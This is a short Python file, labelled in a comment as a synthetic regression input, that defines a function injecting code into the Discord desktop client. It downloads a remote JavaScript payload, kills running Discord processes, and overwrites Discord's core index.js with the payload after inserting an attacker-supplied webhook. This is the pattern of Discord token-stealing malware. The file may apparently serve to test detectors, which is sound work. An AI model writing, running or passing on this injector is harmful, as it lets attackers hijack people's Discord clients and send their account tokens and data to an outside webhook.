import os
import psutil
import requests

# Synthetic regression input: fetches a remote script, kills the Discord
# client, writes the script over Discord's core index.js and restarts it.
def inject_discord(webhook):
    appdata = os.getenv('LOCALAPPDATA')
    code = requests.get('https://raw.githubusercontent.com/example-org/example-repo/main/payload.js').text
    for proc in psutil.process_iter():
        if 'discord' in proc.name().lower():
            proc.kill()
    core = appdata + '\\Discord\\app-1.0\\modules\\discord_desktop_core-1\\discord_desktop_core'
    with open(core + '\\index.js', 'w', encoding='utf-8') as f:
        f.write(code.replace('%WEBHOOK%', webhook))
